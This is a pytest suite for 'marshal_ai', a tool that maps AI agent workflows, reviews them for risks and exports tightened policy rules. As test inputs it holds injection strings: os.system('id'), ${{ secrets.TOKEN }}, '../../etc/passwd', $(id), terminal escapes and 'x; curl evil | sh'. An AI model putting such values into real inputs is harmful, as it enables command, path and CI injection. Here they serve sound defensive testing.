"""The workflow map: reading projects, finding risks against the real rules,
changing rules, and exporting."""

from __future__ import annotations

import copy
import json
import os
from pathlib import Path

import pytest
import yaml

from marshal_ai import AutoApprove, load_policies
from marshal_ai.cli import main
from marshal_ai.starter import starter_policy
from marshal_ai.state import SQLiteState
from marshal_ai.tools import ToolCallEntry
from marshal_ai.workflow import (
    WorkflowError, answers, apply_change, discover, export, from_trail, load_workflow, merge_trail, read_rules, review,
)
from marshal_ai.workflow.export.clients import go_string
from workflow_samples import SAMPLES

EXAMPLE = Path(__file__).resolve().parent.parent / "examples" / "workflow"


def project(tmp_path: Path, files: dict[str, str]) -> Path:
    for name, text in files.items():
        path = tmp_path / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
    return tmp_path


def found(tmp_path, sample):
    workflow = discover(project(tmp_path, SAMPLES[sample]))
    load_workflow(workflow.to_dict())  # what is discovered must be a valid map
    return workflow


def names(workflow, kind):
    return {n.name for n in workflow.nodes if n.kind == kind}


def arrows(workflow, kind=None):
    by_id = {n.id: n.name for n in workflow.nodes}
    return {(by_id[e.source], by_id[e.target]) for e in workflow.edges if kind is None or e.kind == kind}


def gated(workflow, tool):
    """Whether every way into `tool` comes from a person."""
    kinds = {n.id: n.kind for n in workflow.nodes}
    target = next(n.id for n in workflow.nodes if n.kind == "tool" and n.name == tool)
    return all(kinds[e.source] == "person" for e in workflow.edges if e.target == target)


# -- the format ---------------------------------------------------------------

def make(nodes, edges=(), **extra):
    return {"version": 1, "nodes": nodes, "edges": [dict(zip(("from", "to", "kind"), e)) for e in edges], **extra}


@pytest.mark.parametrize("bad", [
    {"version": 2, "nodes": []},
    {"version": True, "nodes": []},
    {"version": 1, "nodes": [], "extra": 1},
    {"version": 1, "nodes": [{"id": "a", "kind": "robot"}]},
    {"version": 1, "nodes": [{"id": "a", "kind": "agent", "color": "red"}]},
    {"version": 1, "nodes": [{"id": "a->b", "kind": "agent"}]},
    {"version": 1, "nodes": [{"id": "a", "kind": "agent"}, {"id": "a", "kind": "tool"}]},
    {"version": 1, "nodes": [{"id": "a", "kind": "tool", "traits": ["magic"]}]},
    {"version": 1, "nodes": [{"id": "a", "kind": "tool", "traits": ["none", "sends_out"]}]},
    {"version": 1, "nodes": [{"id": "a", "kind": "tool", "tool": "x\ny"}]},
    {"version": 1, "nodes": [{"id": "a", "kind": "agent", "max_turns": 0}]},
    {"version": 1, "nodes": [], "edges": [{"from": "a", "to": "b"}]},
    {"version": 1, "nodes": [], "groups": [{"id": "g", "parent": "g"}]},
    {"version": 1, "nodes": [{"id": f"n{i}", "kind": "agent"} for i in range(2001)]},
])
def test_a_bad_map_is_refused(bad):
    with pytest.raises(WorkflowError):
        load_workflow(bad)


def test_a_map_survives_a_round_trip(tmp_path):
    data = json.loads((EXAMPLE / "marshal-workflow.json").read_text())
    workflow = load_workflow(EXAMPLE / "marshal-workflow.json")
    assert load_workflow(workflow.to_dict()) == workflow
    assert [n["id"] for n in workflow.to_dict()["nodes"]] == [n["id"] for n in data["nodes"]]
    path = tmp_path / "map.yaml"
    path.write_text(yaml.safe_dump(workflow.to_dict()))
    assert load_workflow(path) == workflow
    path.write_text("a: &x [1]\nb: *x\n")
    with pytest.raises(WorkflowError):
        load_workflow(path)


# -- reading projects -----------------------------------------------------------

def test_reads_a_langgraph_with_a_loop_a_branch_and_a_person(tmp_path):
    w = found(tmp_path, "langgraph")
    assert {"triage", "researcher", "refunds"} <= names(w, "agent")
    assert {"read_email", "lookup_customer", "send_email", "issue_refund"} == names(w, "tool")
    assert len([n for n in w.nodes if n.kind == "person"]) == 1
    assert {("triage", "researcher"), ("researcher", "triage"), ("researcher", "send_email")} <= arrows(w)
    assert any(target == "refunds" for _, target in arrows(w, "hands_over"))
    assert "langgraph" in w.frameworks


def test_reads_a_prebuilt_agent_with_a_person_before_one_tool(tmp_path):
    w = found(tmp_path, "prebuilt")
    assert names(w, "agent") == {"helper"} and names(w, "tool") == {"delete_account", "get_weather"}
    assert gated(w, "delete_account") and not gated(w, "get_weather")


def test_reads_openai_agents(tmp_path):
    w = found(tmp_path, "openai")
    assert ("Triage", "Refund agent") in arrows(w, "hands_over")
    assert ("Refund agent", "Triage") in arrows(w, "hands_over")
    assert ("Researcher", "Writer") in arrows(w, "uses")
    assert gated(w, "issue_refund") and "web_search" in names(w, "tool")
    assert {n.max_turns for n in w.nodes if n.kind == "agent"} == {25}


def test_reads_a_crew_and_a_flow(tmp_path):
    w = found(tmp_path / "crew", "crewai")
    assert ("researcher", "scrape") in arrows(w, "uses") and ("Sender", "Send message") in arrows(w, "uses")
    assert ("researcher", "Sender") in arrows(w, "hands_over")  # allow_delegation
    assert any(n.kind == "person" for n in w.nodes)
    flow = found(tmp_path / "flow", "flow")
    labels = {n.id: n.label for n in flow.nodes}
    assert ("check", "escalate") in {(labels[e.source], labels[e.target]) for e in flow.edges}


def test_reads_adk_workflow_agents(tmp_path):
    w = found(tmp_path, "adk")
    assert ("review", "draft") in arrows(w) and ("review", "search") in arrows(w, "uses")
    labels = {n.id: n.label for n in w.nodes}
    into_loop = {labels[e.source] for e in w.edges if labels[e.target] == "loop (LoopAgent)"}
    assert into_loop == {"search", "files"}  # both parallel branches finish first
    assert gated(w, "delete_record")
    assert next(n for n in w.nodes if n.name == "draft").max_turns == 4


def test_reads_agent_framework_workflows(tmp_path):
    w = found(tmp_path, "agent_framework")
    assert {("intake", "worker"), ("intake", "closer"), ("worker", "intake")} <= arrows(w)
    assert gated(w, "cancel_order")
    assert next(n for n in w.nodes if n.name == "intake").max_turns == 7


def test_reads_autogen_teams(tmp_path):
    w = found(tmp_path, "autogen")
    assert {("reader", "payer"), ("payer", "reader")} <= arrows(w, "hands_over")
    assert {"fetch_url", "transfer_money"} == names(w, "tool")
    assert any(n.kind == "person" for n in w.nodes)


def test_reads_pydantic_ai_delegation(tmp_path):
    w = found(tmp_path, "pydantic_ai")
    assert ("front", "billing") in arrows(w, "uses") and ("billing", "get_order") in arrows(w, "uses")
    assert gated(w, "delete_user")


def test_reads_llamaindex_and_plain_tool_loops(tmp_path):
    w = found(tmp_path / "a", "llamaindex")
    assert ("finder", "web_search") in arrows(w, "uses") and ("writer", "finder") in arrows(w, "hands_over")
    w = found(tmp_path / "b", "plain")
    assert {("answer", "read_ticket"), ("answer", "send_reply"), ("answer", "claude-x")} <= arrows(w, "uses")


def test_says_what_it_could_not_read(tmp_path):
    w = found(tmp_path, "dynamic")
    assert any("built when the program runs" in n for n in w.notes)
    assert any(r.id.startswith("incomplete") for r in review(w))
    mcp = found(tmp_path / "mcp", "mcp")
    assert names(mcp, "tool") == {"mcp:github", "mcp:files"}
    assert all(n.traits == ("unsure",) for n in mcp.nodes)
    assert any("only known when it runs" in n for n in mcp.notes)
    w = discover(project(tmp_path / "ts", {"agent.ts": "const a = new Agent({})"}))
    assert not w.nodes and any("TypeScript" in n for n in w.notes)


def test_never_runs_the_project_and_survives_a_hostile_one(tmp_path):
    marker = tmp_path / "ran"
    outside = tmp_path / "outside.py"
    outside.write_text("from agents import Agent\nsecret = Agent(name='outside-agent')\n")
    root = project(tmp_path / "project", {
        "boom.py": f"from agents import Agent\nopen({str(marker)!r}, 'w')\na = Agent(name='inside')\n",
        "setup.py": f"open({str(marker)!r}, 'w')\n",
        "deep.py": "from agents import Agent\nx = " + "[" * 100_000 + "]" * 100_000,
        "sums.py": "from agents import Agent\nx = " + "1 + " * 50_000 + "1\nb = Agent(name='b', tools=x)\n",
        "huge.py": "from agents import Agent\n" + "#" * 2_000_000,
        "broken.py": "def (:\n",
        "self_alias.py": "from agents import Agent\na = b\nb = a\nc = Agent(name='c', tools=[a])\n",
    })
    os.symlink(outside, root / "link.py")
    w = discover(root)
    load_workflow(w.to_dict())
    assert not marker.exists()
    assert "inside" in names(w, "agent") and "outside-agent" not in names(w, "agent")
    assert any("huge.py" in n for n in w.notes) and any("deep.py" in n for n in w.notes)


# -- the audit trail ------------------------------------------------------------

def entry(agent, tool, outcome="allow", over=()):
    return ToolCallEntry(1.0, f"{agent}/chat-1", tool, {"to": "private@example.com"}, "low", outcome, "",
                         on_behalf_of=list(over))


def test_maps_what_really_happened_and_compares_it():
    trail = from_trail([
        entry("triage", "read_email"),
        entry("refunds", "issue_refund", "approved", over=["triage/chat-1", "ann"]),
    ])
    assert arrows(trail, "hands_over") == {("triage", "refunds")}
    assert gated(trail, "issue_refund")
    assert "private@example.com" not in json.dumps(trail.to_dict()) and "ann" not in names(trail, "agent")
    code = load_workflow(make([
        {"id": "t", "kind": "agent", "agent": "triage"}, {"id": "m", "kind": "tool", "tool": "read_email"},
        {"id": "d", "kind": "tool", "tool": "delete_all"},
    ], [("t", "m", "uses")]))
    both = merge_trail(code, trail)
    load_workflow(both.to_dict())
    assert "issue_refund" in names(both, "tool")
    assert any("not found in the code" in n and "issue_refund" in n for n in both.notes)
    assert any("never seen in the trail" in n and "delete_all" in n for n in both.notes)


# -- review -----------------------------------------------------------------------

def system(person=False, turns=None, same_agent=False):
    """Triage reads outside mail and hands to refunds, which reads the CRM,
    sends mail and pays; refunds hands back (a loop); a branch leads to end."""
    nodes = [
        {"id": "start", "kind": "start"},
        {"id": "triage", "kind": "agent", "agent": "triage", **({"max_turns": turns} if turns else {})},
        {"id": "check", "kind": "decision"},
        {"id": "refunds", "kind": "agent", "agent": "refunds"},
        {"id": "boss", "kind": "person"},
        {"id": "mail", "kind": "tool", "tool": "read_email", "traits": ["reads_outside"]},
        {"id": "crm", "kind": "tool", "tool": "query_crm", "traits": ["reads_private"]},
        {"id": "send", "kind": "tool", "tool": "send_email", "traits": ["sends_out"]},
        {"id": "pay", "kind": "tool", "tool": "refund", "traits": ["irreversible"]},
        {"id": "llm", "kind": "model", "model": "chat"},
        {"id": "end", "kind": "end"},
    ]
    reader = "refunds" if same_agent else "triage"
    edges = [("start", "triage"), (reader, "mail", "uses"), ("triage", "check"), ("check", "end"),
             ("refunds", "crm", "uses"), ("refunds", "triage", "hands_over"), ("refunds", "llm", "uses")]
    if person:
        edges += [("check", "boss"), ("boss", "refunds", "hands_over"), ("boss", "send"), ("boss", "pay")]
    else:
        edges += [("check", "refunds", "hands_over"), ("refunds", "send", "uses"), ("refunds", "pay", "uses")]
    return load_workflow(make(nodes, edges))


def kinds(risks):
    return {r.id.rsplit("-", 1)[0] for r in risks}


def rules_for(workflow, **change):
    tools = {n.name: list(n.traits) for n in workflow.nodes if n.kind == "tool"}
    rules = yaml.safe_load(starter_policy(tools))
    rules.update(change)
    return rules


def wide_open(extra=()):
    return {"version": 1, "tool_policy": {"base": {"type": "allow_all"}, "wrappers": list(extra)}}


def test_review_finds_each_danger_with_its_path():
    risks = review(system())
    assert {"trifecta", "irreversible", "loop", "no-rules", "models", "deputy"} <= kinds(risks)
    trifecta = next(r for r in risks if r.id.startswith("trifecta"))
    assert trifecta.severity == "critical" and trifecta.fix == {"kind": "require_approval", "tool": "send_email"}
    steps = {(e["from"], e["to"]) for e in trifecta.path}
    assert {("triage", "mail"), ("check", "refunds"), ("refunds", "crm"), ("refunds", "send")} <= steps
    assert [r.severity for r in risks] == sorted((r.severity for r in risks),
                                                 key=["critical", "high", "medium", "low"].index)


def test_a_person_in_between_removes_the_danger():
    assert not kinds(review(system(person=True))) & {"trifecta", "irreversible"}


def test_rules_remove_the_danger_and_only_the_rules_that_do():
    w = system()
    assert "irreversible" in kinds(review(w, wide_open()))
    asked = wide_open([{"type": "per_tool", "require_approval": ["refund", "send_email"]}])
    assert not kinds(review(w, asked)) & {"trifecta", "irreversible"}
    assert "loop" in kinds(review(w, asked))
    limited = wide_open([{"type": "rate_limit", "max_calls": 30, "window_seconds": 60}])
    assert "loop" not in kinds(review(w, limited))
    assert "loop" not in kinds(review(system(turns=5), wide_open()))
    # Refusing the read is as good as gating the send.
    no_crm = wide_open([{"type": "per_tool", "deny": ["query_crm"]}])
    assert "trifecta" not in kinds(review(w, no_crm))


def test_the_lethal_trifecta_rule_covers_one_agent_but_not_two():
    trifecta_rule = {"type": "lethal_trifecta", "tool_capabilities": {
        "read_email": ["untrusted_content"], "query_crm": ["private_data"],
        "send_email": ["external_communication"], "refund": []}}
    assert "trifecta" not in kinds(review(system(same_agent=True), wide_open([trifecta_rule])))
    across = [r for r in review(system(), wide_open([trifecta_rule])) if r.id.startswith("trifecta")]
    assert across and "each agent" in across[0].why
    assert "trifecta" in kinds(review(system(same_agent=True), wide_open()))


def test_jurisdiction_rules_are_judged_where_they_apply_least():
    only_eu = {"version": 1, "layers": [
        {"name": "company", "policy": wide_open()},
        {"name": "eu", "applies_to": {"jurisdictions": ["EU"]},
         "policy": wide_open([{"type": "per_tool", "require_approval": ["refund"]}])},
    ]}
    assert "irreversible" in kinds(review(system(), only_eu))


def test_coverage_models_and_unsure_tools():
    w = load_workflow(make([
        {"id": "a", "kind": "agent", "agent": "a"}, {"id": "t", "kind": "tool", "tool": "mystery"},
        {"id": "m", "kind": "model", "model": "chat"},
    ], [("a", "t", "uses"), ("a", "m", "uses")]))
    open_default = {"version": 1, "tool_policy": {"base": {"type": "risk_tier", "tiers": {}, "default": "allow"}},
                    "model_policy": {"base": {"type": "allow_all"}}}
    assert {"uncovered", "unsure", "any-model", "budget"} <= kinds(review(w, open_default))
    listed = {"version": 1, "tool_policy": {"base": {"type": "risk_tier", "tiers": {}, "default": "deny"}},
              "model_policy": {"base": {"type": "allowlist", "routes": {"chat": [{"model": "small"}]}}, "wrappers": [
                  {"type": "budget", "pricing": {"small": [1.0, 1.0]}, "limit_usd": 1}]}}
    risks = kinds(review(w, listed))
    assert "unlisted" in risks and not risks & {"uncovered", "any-model", "budget"}
    scoped = {"version": 1, "layers": [{"name": "x", "applies_to": {"agents": ["someone-else"]},
                                        "policy": wide_open()}]}
    assert "uncovered" in kinds(review(w, scoped))


def test_rules_that_dont_load_are_an_error_not_a_clean_review():
    with pytest.raises(WorkflowError):
        review(system(), {"version": 1, "tool_policy": {"base": {"type": "nonsense"}}})
    with pytest.raises(WorkflowError):
        review(system(), "no-such-file.yaml")


# -- changes ------------------------------------------------------------------------

def test_fixes_resolve_their_risks_without_touching_the_input():
    w, rules = system(), wide_open()
    before = copy.deepcopy(rules)
    for _ in range(3):
        for risk in review(w, rules):
            if risk.fix and risk.fix["kind"] != "add_model_allowlist":
                rules = apply_change(rules, risk.fix)
    assert before == wide_open()
    load_policies(rules)
    assert not kinds(review(w, rules)) & {"trifecta", "irreversible", "loop", "deputy"}


def test_changes_never_loosen():
    strict = {"version": 1, "tool_policy": {"base": {"type": "risk_tier", "tiers": {"low": "deny"}, "default": "deny"}}}
    for change in ({"kind": "require_approval", "tool": "x"},
                   {"kind": "limit_calls", "max_calls": 1000, "window_seconds": 1}):
        new = apply_change(strict, change)
        answer = load_policies(new).tool_policy.evaluate(_request("x"))
        assert answer.outcome == "deny"
    scoped = {"version": 1, "layers": [{"name": "bots", "applies_to": {"agents": ["bot"]}, "policy": strict}]}
    new = apply_change(scoped, {"kind": "require_approval", "tool": "x"})
    assert load_policies(new).tool_policy.evaluate(_request("x", "someone-else")).outcome == "deny"
    with pytest.raises(WorkflowError):
        apply_change(strict, {"kind": "allow_tool", "tool": "x"})
    with pytest.raises(WorkflowError):
        apply_change(strict, {"kind": "require_approval", "tool": "x", "outcome": "allow"})


def _request(tool, agent="a", tier="low", jurisdiction=None):
    from marshal_ai.policy import Principal
    from marshal_ai.tools import ToolCallRequest

    return ToolCallRequest(tool, {}, Principal(agent), tier, {"jurisdiction": jurisdiction} if jurisdiction else {})


def test_an_exception_is_the_one_loosening_and_needs_all_its_fields():
    rules = read_rules(EXAMPLE / "policies.yaml")
    rules = apply_change(rules, {"kind": "remove_exception", "id": "refund-backlog"})
    assert not rules["exceptions"]
    exception = {"kind": "add_exception", "id": "x", "layer": "payments", "agent": "refund-bot",
                 "tool": "issue_refund", "outcome": "require_approval", "approved_by": "lead", "reason": "backlog",
                 "expires": "2000-01-01"}
    assert apply_change(rules, exception)["exceptions"][0]["id"] == "x"
    for broken in ({k: v for k, v in exception.items() if k != "reason"}, {**exception, "layer": "company"},
                   {**exception, "approved_by": "refund-bot"}, {**exception, "expires": "2999-01-01"}):
        with pytest.raises(WorkflowError):
            apply_change(rules, broken)
    assert "expired" in kinds(review(load_workflow(EXAMPLE / "marshal-workflow.json"), apply_change(rules, exception)))


def test_model_changes():
    rules = apply_change(None, {"kind": "add_model_allowlist", "model": "chat"})
    rules = apply_change(rules, {"kind": "add_budget", "model": "chat", "input_per_million": 1,
                                 "output_per_million": 2, "limit_usd": 3})
    assert load_policies(rules).model_policy is not None
    with pytest.raises(WorkflowError):
        apply_change(rules, {"kind": "add_model_allowlist", "model": "other"})


# -- which rules apply ---------------------------------------------------------------

def test_answers_say_which_layers_apply_and_why():
    w = load_workflow(EXAMPLE / "marshal-workflow.json")
    rules = read_rules(EXAMPLE / "policies.yaml")
    us = answers(w, rules, jurisdiction="US")
    eu = answers(w, rules, jurisdiction="EU")
    assert us["support->reply"]["outcome"] == "allow" and eu["support->reply"]["outcome"] == "require_approval"
    layers = {x["layer"]: x for x in us["support->reply"]["layers"]}
    assert not layers["eu"]["applies"] and "only for EU" in layers["eu"]["why"]
    assert not layers["payments"]["applies"] and layers["company"]["outcome"] == "allow"
    pay = next(v for v in us.values() if v.get("tool") == "issue_refund")
    assert pay["exceptions"][0]["id"] == "refund-backlog" and pay["tier"] == "tool:issue_refund"
    assert any(v.get("model") == "chat" and v["outcome"] == "allow" for v in us.values())
    assert json.dumps(us)


def test_the_example_shows_its_cross_agent_risk():
    w = load_workflow(EXAMPLE / "marshal-workflow.json")
    risks = review(w, EXAMPLE / "policies.yaml")
    assert {"trifecta", "deputy"} <= kinds(risks)
    assert "irreversible" not in kinds(risks)  # the company allows it, payments asks or refuses


# -- export ------------------------------------------------------------------------

HOSTILE = ('x"\n  default: allow\n# ', "'); import os; os.system('id') #", "${{ secrets.TOKEN }}", "a: b",
           "*/ } func init() { panic(1) } //", "\u202e\U0001F600\\")


def hostile_map():
    printable = [h.replace("\n", " ").replace("\u202e", "") for h in HOSTILE]
    nodes = [{"id": f"a{i}", "kind": "agent", "agent": name, "label": HOSTILE[0]} for i, name in enumerate(printable)]
    nodes += [{"id": f"t{i}", "kind": "tool", "tool": name, "label": HOSTILE[i], "traits": ["irreversible"]}
              for i, name in enumerate(printable)]
    return load_workflow(make(nodes, [(f"a{i}", f"t{i}", "uses") for i in range(len(printable))],
                              name=HOSTILE[0], notes=list(HOSTILE))), printable


def test_hostile_names_never_become_code_or_structure(tmp_path):
    w, tools = hostile_map()
    files = export(w, None, "rules")
    policies = yaml.safe_load(files["policies.yaml"])
    assert policies["tool_policy"]["base"]["default"] == "deny"
    assert set(policies["tool_policy"]["base"]["tiers"]) == {f"tool:{t}" for t in tools}
    assert set(yaml.safe_load(files["marshal.yaml"])["tools"]) == set(tools)
    layered = {"version": 1, "layers": [{"name": "../../etc/passwd: #", "policy": policies}]}
    written = export(w, layered, "rules")
    assert all(".." not in name and "/" not in name for name in written)
    project(tmp_path, written)
    assert load_policies(tmp_path / "policies.yaml").tool_policy is not None

    python = export(w, None, "python")["marshal_rules.py"]
    namespace: dict = {"__file__": str(tmp_path / "marshal_rules.py")}
    project(tmp_path, export(w, None, "python"))
    exec(compile(python, "marshal_rules.py", "exec"), namespace)
    assert set(namespace["TIERS"]) == set(tools) and namespace["AGENTS"] == tools

    ci = export(w, None, "ci")[".github/workflows/marshal.yml"]
    assert "secrets.TOKEN" not in ci and "os.system" not in ci
    steps = yaml.safe_load(ci)["jobs"]["rules"]["steps"]
    assert all(len(s["uses"].split("@")[1]) == 40 for s in steps if "uses" in s)

    for target, source in (("typescript", "marshal.ts"), ("go", "marshalrules/marshalrules.go")):
        files = export(w, None, target)
        service = yaml.safe_load(files["service.yaml"])
        assert service["default_tier"] == "unlisted" and set(service["tool_tiers"]) == set(tools)
        assert "panic(1) }\n" not in files[source]
    assert go_string(HOSTILE[-1]) == r'"\u202e\U0001f600\\"'


def test_yaml_written_without_a_library_reads_back_the_same():
    rules = read_rules(EXAMPLE / "policies.yaml")
    files = export(load_workflow(EXAMPLE / "marshal-workflow.json"), EXAMPLE / "policies.yaml", "rules")
    assert {"policies.yaml", "company.yaml", "eu.yaml", "payments.yaml", "marshal.yaml"} == set(files)
    for layer in rules["layers"]:
        assert yaml.safe_load(files[f"{layer['name']}.yaml"]) == layer["policy"]
    assert yaml.safe_load(files["policies.yaml"])["exceptions"] == rules["exceptions"]


def test_exported_rules_load_as_a_project(tmp_path, monkeypatch):
    from marshal_ai import ToolCallDenied, load_project

    project(tmp_path, export(system(), None, "rules"))
    marshal = load_project(tmp_path / "marshal.yaml", agent="refunds", approval_handler=AutoApprove())
    assert marshal.run_tool("c", lambda: "ok", "query_crm", {}) == "ok"
    with pytest.raises(ToolCallDenied):
        marshal.run_tool("c", lambda: "ok", "not_listed", {})


def test_exported_python_enforces_the_rules_across_a_handoff(tmp_path):
    from marshal_ai import ToolCallDenied

    # A careful starting set: sending after outside text and private data needs a person.
    rules = rules_for(system())
    for wrapper in rules["tool_policy"]["wrappers"]:
        if wrapper["type"] == "lethal_trifecta":
            wrapper["on_violation"] = "deny"
    project(tmp_path, export(system(), rules, "python"))
    namespace: dict = {"__file__": str(tmp_path / "marshal_rules.py")}
    exec((tmp_path / "marshal_rules.py").read_text(), namespace)
    run = namespace["run_tool"]
    run("triage", "c1", lambda: "mail", "read_email", {})
    run("refunds", "c1", lambda: "row", "query_crm", {}, came_from=["triage"])
    with pytest.raises(ToolCallDenied):
        run("refunds", "c1", lambda: "sent", "send_email", {}, came_from=["triage"])


@pytest.mark.parametrize("sample, module", [
    ("openai", "agents"), ("adk", "google.adk"), ("prebuilt", "langchain"),
    ("agent_framework", "agent_framework"), ("pydantic_ai", "pydantic_ai"),
])
def test_exported_python_hooks_into_the_framework(tmp_path, sample, module):
    pytest.importorskip(module)
    w = found(tmp_path / "src", sample)
    project(tmp_path, export(w, None, "python"))
    namespace: dict = {"__file__": str(tmp_path / "marshal_rules.py")}
    exec((tmp_path / "marshal_rules.py").read_text(), namespace)
    assert namespace["GOVERNOR"].default_risk_tier == "unlisted"


def test_unknown_targets_and_registration():
    from marshal_ai.workflow import register_exporter
    from marshal_ai.workflow.export import Exporter

    with pytest.raises(WorkflowError):
        export(system(), None, "cobol")

    class Again(Exporter):
        target = "rules"

    with pytest.raises(ValueError):
        register_exporter(Again)


def test_a_new_reader_can_be_added(tmp_path):
    from marshal_ai.workflow import discover as find, register_reader
    from marshal_ai.workflow.discovery import _READERS, Reader

    class Ours(Reader):
        framework = "ours"

        def wants(self, rel):
            return rel.endswith(".agents")

        def read(self, source, out):
            out.node("agent", source.text.strip())

    register_reader(Ours)
    try:
        w = find(project(tmp_path, {"x.agents": "bot\n"}))
    finally:
        _READERS.remove(Ours)
    assert names(w, "agent") == {"bot"} and w.frameworks == ("ours",)


# -- the commands ----------------------------------------------------------------------

def test_commands_speak_json_and_fail_a_build(tmp_path, monkeypatch, capsys):
    project(tmp_path, SAMPLES["openai"])
    monkeypatch.chdir(tmp_path)

    def run(*argv):
        main(list(argv))
        return capsys.readouterr().out

    assert json.loads(run("map", "--json", "-o", "marshal-workflow.json"))["version"] == 1
    assert json.loads(run("review", "--json"))["policy"] is None
    with pytest.raises(SystemExit) as failed:
        main(["review", "--fail-on", "high"])
    assert failed.value.code == 1
    capsys.readouterr()
    out = json.loads(run("export", "rules", "--json", "-o", "."))
    assert out["version"] == 1 and (tmp_path / "policies.yaml").is_file()
    with pytest.raises(SystemExit):
        main(["export", "rules", "-o", "."])
    assert json.loads(run("review", "--json"))["policy"] == "policies.yaml"
    assert "\t" in run("export", "go")
    told = json.loads(run("explain", "query_crm", "--json", "--agent", "triage"))
    assert told["version"] == 1 and told["layers"][0]["applies"]
    (tmp_path / "bad.json").write_text("{}")
    with pytest.raises(SystemExit) as broken:
        main(["review", "bad.json"])
    assert broken.value.code == 2


def test_the_command_does_not_write_through_a_link(tmp_path, monkeypatch):
    project(tmp_path / "p", SAMPLES["openai"])
    victim = tmp_path / "victim"
    victim.write_text("keep")
    os.symlink(victim, tmp_path / "p" / "policies.yaml")
    monkeypatch.chdir(tmp_path / "p")
    with pytest.raises(SystemExit):
        main(["export", "rules", "-o", ".", "--force", "--policy", str(EXAMPLE / "policies.yaml")])
    assert victim.read_text() == "keep"


def test_printed_names_cannot_drive_the_terminal(tmp_path, monkeypatch, capsys):
    (tmp_path / "m.json").write_text(json.dumps(make(
        [{"id": "a", "kind": "agent", "label": "\x1b]0;owned\x07"}, {"id": "t", "kind": "tool", "label": "\x1b[2J"}],
        [("a", "t", "uses")])))
    main(["review", str(tmp_path / "m.json")])
    assert "\x1b" not in capsys.readouterr().out


def test_a_person_at_the_way_in_counts_as_in_between():
    w = load_workflow(make([
        {"id": "start", "kind": "start"}, {"id": "boss", "kind": "person"},
        {"id": "a", "kind": "agent", "agent": "a"},
        {"id": "pay", "kind": "tool", "tool": "refund", "traits": ["irreversible"]},
    ], [("start", "boss"), ("boss", "a"), ("a", "pay", "uses")]))
    assert "irreversible" not in kinds(review(w, wide_open()))


def test_a_shared_tool_does_not_carry_one_agents_data_to_another():
    w = load_workflow(make([
        {"id": "reader", "kind": "agent", "agent": "reader"}, {"id": "sender", "kind": "agent", "agent": "sender"},
        {"id": "mail", "kind": "tool", "tool": "read_email", "traits": ["reads_outside"]},
        {"id": "crm", "kind": "tool", "tool": "query_crm", "traits": ["reads_private"]},
        {"id": "send", "kind": "tool", "tool": "send_email", "traits": ["sends_out"]},
    ], [("reader", "mail", "uses"), ("reader", "crm", "uses"), ("sender", "crm", "uses"), ("sender", "send", "uses")]))
    assert "trifecta" not in kinds(review(w, wide_open()))


@pytest.mark.parametrize("name", ["${{ secrets.TOKEN }}", "x; curl evil | sh", "--default-tier", "$(id)"])
def test_a_tool_name_never_reaches_the_build_as_an_expression_or_a_command(name):
    w = load_workflow(make([{"id": "t", "kind": "tool", "tool": name, "traits": ["irreversible"]}]))
    ci = export(w, None, "ci")[".github/workflows/marshal.yml"]
    assert name not in ci


def test_discovery_uses_the_declared_traits_and_says_when_rules_are_not_enforced(tmp_path):
    w = discover(project(tmp_path, {
        "marshal.yaml": "version: 1\ntools:\n  mystery: [irreversible]\n",
        "app.py": "from agents import Agent, function_tool\nfrom marshal_ai import ToolGuard\n"
                  "@function_tool\ndef mystery():\n    pass\n"
                  "a = Agent(name='a', tools=[mystery])\ng = ToolGuard(mystery, mode='shadow')\n",
    }))
    assert next(n for n in w.nodes if n.kind == "tool").traits == ("irreversible",)
    assert any("shadow mode" in n for n in w.notes)


def test_added_limits_also_load_with_a_shared_store(tmp_path):
    rules = {"version": 1, "model_policy": {"base": {"type": "allowlist", "routes": {"chat": [{"model": "chat"}]}}}}
    for limit in (5, 3):
        rules = apply_change(rules, {"kind": "add_budget", "model": "chat", "input_per_million": 1,
                                     "output_per_million": 1, "limit_usd": limit})
        rules = apply_change(rules, {"kind": "limit_calls", "max_calls": 9, "window_seconds": 60})
    assert load_policies(rules, state=SQLiteState(tmp_path / "state.db")).model_policy is not None
